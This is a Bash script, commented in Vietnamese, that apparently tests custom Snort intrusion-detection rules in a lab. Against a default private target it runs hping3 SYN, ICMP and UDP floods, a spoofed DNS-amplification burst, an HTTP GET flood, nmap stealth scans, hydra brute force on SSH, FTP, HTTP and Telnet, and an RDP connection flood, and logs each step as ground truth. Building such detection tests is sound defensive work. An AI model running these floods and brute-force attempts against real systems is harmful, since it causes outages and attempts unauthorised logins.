#!/usr/bin/env bash
# test_attacks.sh.
# Phủ toàn bộ rule tự viết.
# Cần cài: sudo apt-get install -y hping3 nmap hydra apache2-utils
# Dùng:    sudo bash scripts/test_attacks.sh <target-ip>   (mặc định: 192.168.189.138)
#
# Ground-truth: mỗi bước tấn công ghi một dòng vào scripts/attack_logs/attack_<UTC>.csv,
# cùng cột với benign_traffic.sh để script đánh giá đọc chung:
#   start_utc,end_utc,label,client_ip,target_ip,activity,result
#   label    = loại tấn công (ddos | port-scan | brute-force), khớp category của Snort
#   activity = bước cụ thể (syn_flood, xmas_scan, ssh_brute, ...)
set -uo pipefail

TARGET="${1:-192.168.189.138}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLIST="$SCRIPT_DIR/wordlists/small.txt"

command -v hping3 >/dev/null || { echo "Thiếu hping3: sudo apt-get install -y hping3"; exit 1; }
command -v nmap   >/dev/null || { echo "Thiếu nmap: sudo apt-get install -y nmap"; exit 1; }
command -v hydra  >/dev/null || { echo "Thiếu hydra: sudo apt-get install -y hydra"; exit 1; }
[ -f "$WORDLIST" ] || { echo "Thiếu wordlist: $WORDLIST"; exit 1; }

# --- Ground-truth ---
LOG_DIR="$SCRIPT_DIR/attack_logs"
mkdir -p "$LOG_DIR"
ATTACKER_IP="$(ip -4 route get "$TARGET" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="src") print $(i+1)}')"
GT_FILE="$LOG_DIR/attack_$(date -u +%Y%m%dT%H%M%SZ).csv"
echo "start_utc,end_utc,label,client_ip,target_ip,activity,result" > "$GT_FILE"

now() { date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }

# step <label> <activity> <lệnh...>: chạy một bước tấn công, ghi lúc bắt đầu/kết thúc.
step() {
    local label="$1" activity="$2"; shift 2
    local start end
    start="$(now)"
    "$@"
    end="$(now)"
    echo "$start,$end,$label,$ATTACKER_IP,$TARGET,$activity,done" >> "$GT_FILE"
}

# Chạy bằng sudo -> file thuộc root; trả lại cho user gọi sudo để dễ xem/xoá.
give_back_log() { [ -n "${SUDO_USER:-}" ] && chown -R "$SUDO_USER:" "$LOG_DIR" 2>/dev/null; }
trap give_back_log EXIT

# --- Các bước tấn công ---

# Flood trong 5 giây (KHÔNG dùng -c để chắc chắn vượt ngưỡng detection_filter;
# timeout để tránh treo). hping3 --flood gửi hàng chục nghìn gói/giây.
flood() { timeout 5 sudo hping3 "$@" --flood "$TARGET" || true; }

dns_amplification() {
    sudo hping3 --udp -s 53 -k -p 40000 -d 600 -i u10000 -c 100 "$TARGET" 2>/dev/null || true
}

http_get_flood() {
    if command -v ab >/dev/null; then
        ab -n 3000 -c 50 "http://$TARGET/" >/dev/null 2>&1 || true
    else
        echo "       (không có 'ab': sudo apt-get install -y apache2-utils) — dùng curl vòng lặp"
        for _ in $(seq 400); do curl -s -o /dev/null -m 1 "http://$TARGET/" || true; done
    fi
}

ssh_brute() {
    # Ngưỡng rule SSH đã tăng (tinh chỉnh benign 11/12) nên 30 mật khẩu không còn đủ.
    # Danh sách 500 mật khẩu = small.txt + mật khẩu sinh tự động; rule chỉ cần hydra
    # chạy liên tục > 60 s nên tự ngắt sau 90 s, không cần thử hết.
    local list
    list="$(mktemp)"
    { cat "$WORDLIST"; for i in $(seq -w 1 1000); do echo "pass$i"; done; } \
        | grep -vxF "Kh0ngDoan@Duoc" | head -n 500 > "$list"
    # 16 luồng: với -t 4 hydra chỉ mở ~6-7 kết nối/phút (bằng admin bận) nên không vượt ngưỡng.
    timeout 90 sudo hydra -t 16 -l root -P "$list" "ssh://$TARGET" || true
    rm -f "$list"
}

http_login_post() {
    for _ in $(seq 20); do
        curl -s -o /dev/null -m 2 -d 'user=admin&pass=x' "http://$TARGET/login" || true
    done
}

rdp_flood() {
    local cr='\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00'
    for _ in $(seq 10); do
        printf "$cr" | timeout 2 bash -c "cat >/dev/tcp/$TARGET/3389" 2>/dev/null || true
    done
}

echo "== Target: $TARGET  (attacker: $ATTACKER_IP) =="
echo "== Ground-truth: $GT_FILE =="

# --- DDoS / DoS ---
echo "[1/13] DDoS: SYN flood         -> rule 1000001"
step ddos syn_flood          flood -S -p 80
echo "[2/13] DDoS: RST flood         -> rule 1000002"
step ddos rst_flood          flood -R -p 80
echo "[3/13] DDoS: ICMP flood        -> rule 1000003"
step ddos icmp_flood         flood --icmp
echo "[4/13] DDoS: UDP flood         -> rule 1000004"
step ddos udp_flood          flood --udp -p 53
echo "[5/13] DDoS: DNS amplification -> rule 1000005 (phản hồi DNS lớn >512B, src port 53)"
step ddos dns_amplification  dns_amplification
echo "[6/13] DDoS: HTTP GET flood    -> rule 1000006"
step ddos http_get_flood     http_get_flood

# --- Quét cổng ---
echo "[7/13] Quét cổng: SYN / FIN / XMAS / NULL -> inspector + 1001001/1001003 + XMAS built-in"
step port-scan syn_scan      sudo nmap -sS -p 1-1024 "$TARGET"
step port-scan fin_scan      sudo nmap -sF -p 1-1024 "$TARGET"
step port-scan xmas_scan     sudo nmap -sX -p 1-1024 "$TARGET"
step port-scan null_scan     sudo nmap -sN -p 1-1024 "$TARGET"

# --- Brute force ---
echo "[8/13]  Brute force: SSH    -> rule 1002001/1002002 (500 mật khẩu, 16 luồng, tối đa 90 s)"
step brute-force ssh_brute   ssh_brute

echo "[9/13]  Brute force: FTP    -> rule 1002003 (530 Login incorrect)"
step brute-force ftp_brute   sudo hydra -t 4 -l test  -P "$WORDLIST" "ftp://$TARGET"

echo "[10/13] HTTP Basic-Auth 401 -> rule 1002005"
step brute-force http_basic_brute  sudo hydra -t 4 -l admin -P "$WORDLIST" "$TARGET" http-get /protected/

echo "[11/13] HTTP login POST     -> rule 1002004"
step brute-force http_login_post   http_login_post

echo "[12/13] Brute force: Telnet -> rule 1002006 (Login incorrect)"
# hydra telnet hay bị treo 1 task sau khi đã thử xong -> tự ngắt sau 90 s
step brute-force telnet_brute  timeout 90 sudo hydra -t 4 -l test  -P "$WORDLIST" "telnet://$TARGET"

echo "[13/13] RDP connection flood -> rule 1002007 (X.224 Connection Request)"
step brute-force rdp_flood   rdp_flood

echo
echo "Xong. Ground-truth: $GT_FILE"
